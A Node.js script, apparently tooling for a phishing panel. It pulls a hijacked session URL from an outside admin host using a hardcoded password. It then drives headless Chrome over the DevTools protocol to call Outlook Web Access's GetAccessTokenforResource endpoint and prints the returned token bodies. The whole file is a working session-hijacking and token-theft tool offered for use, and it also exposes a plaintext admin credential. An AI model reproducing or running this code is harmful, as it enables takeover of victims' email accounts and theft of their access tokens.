'use strict';
const fs = require('fs'); const os = require('os'); const path = require('path'); const { spawn } = require('child_process');
const BASIC = 'Basic ' + Buffer.from('admin:Mathebulalungile!1').toString('base64');
const CHROME = process.env.CHROME_PATH || 'C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe';
const CDP = Number(process.env.CDP_PORT || 9740); const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
(async () => {
  const r = await fetch('https://admin.cloudcrn.live/live/' + encodeURIComponent(process.env.SID), { headers: { authorization: BASIC }, redirect: 'manual' });
  const live = r.headers.get('location');
  const profile = path.join(os.tmpdir(), 'sable-gat-' + Math.random().toString(36).slice(2, 7));
  const chrome = spawn(CHROME, ['--headless=new', '--disable-gpu', '--no-first-run', `--user-data-dir=${profile}`, `--remote-debugging-port=${CDP}`, 'about:blank'], { stdio: 'ignore' });
  const cleanup = () => { try { chrome.kill(); } catch (e) {} try { fs.rmSync(profile, { recursive: true, force: true }); } catch (e) {} };
  let t = null; for (let i = 0; i < 60 && !t; i++) { await sleep(300); try { const l = await (await fetch(`http://127.0.0.1:${CDP}/json/list`)).json(); t = l.find((x) => x.type === 'page'); } catch (e) {} }
  const ws = new WebSocket(t.webSocketDebuggerUrl); let id = 0; const reqs = {};
  await new Promise((res) => { ws.onopen = res; });
  ws.onmessage = (e) => { const m = JSON.parse(e.data); const p = m.params || {};
    if (m.method === 'Network.responseReceived' && /GetAccessTokenforResource/.test(p.response.url)) reqs[p.requestId] = p.response.status;
  };
  const cmd = (m, p) => new Promise((res) => { const my = ++id; const h = (e) => { const x = JSON.parse(e.data); if (x.id === my) { ws.removeEventListener('message', h); res(x.result); } }; ws.addEventListener('message', h); ws.send(JSON.stringify({ id: my, method: m, params: p || {} })); });
  await cmd('Runtime.enable'); await cmd('Network.enable'); await cmd('Page.enable');
  await cmd('Page.navigate', { url: live }); await sleep(35000);
  const ev = async (x) => { const rr = await cmd('Runtime.evaluate', { expression: x, returnByValue: true, awaitPromise: true }); return rr && rr.result ? rr.result.value : undefined; };
  const U = "'/owa/service.svc?action=GetAccessTokenforResource&UA=0&app=Mail&n=901'";
  console.log('shim default:', await ev(`window.fetch(${U},{method:'POST'}).then(function(r){return r.status}).catch(function(e){return 'ERR '+e.message})`));
  console.log('empty auth :', await ev(`window.fetch(${U},{method:'POST',headers:{'Authorization':''}}).then(function(r){return r.status}).catch(function(e){return 'ERR '+e.message})`));
  const entries = Object.entries(reqs).slice(0, 3);
  console.log('GetAccessTokenforResource responses:', JSON.stringify(entries));
  for (const [rid, st] of entries.slice(0, 2)) {
    try { const b = await cmd('Network.getResponseBody', { requestId: rid }); console.log('status', st, 'body:', String(b.body).slice(0, 300)); } catch (e) { console.log('body err', e.message); }
  }
  ws.close(); cleanup(); process.exit(0);
})().catch((e) => { console.error('FATAL', e); process.exit(1); });
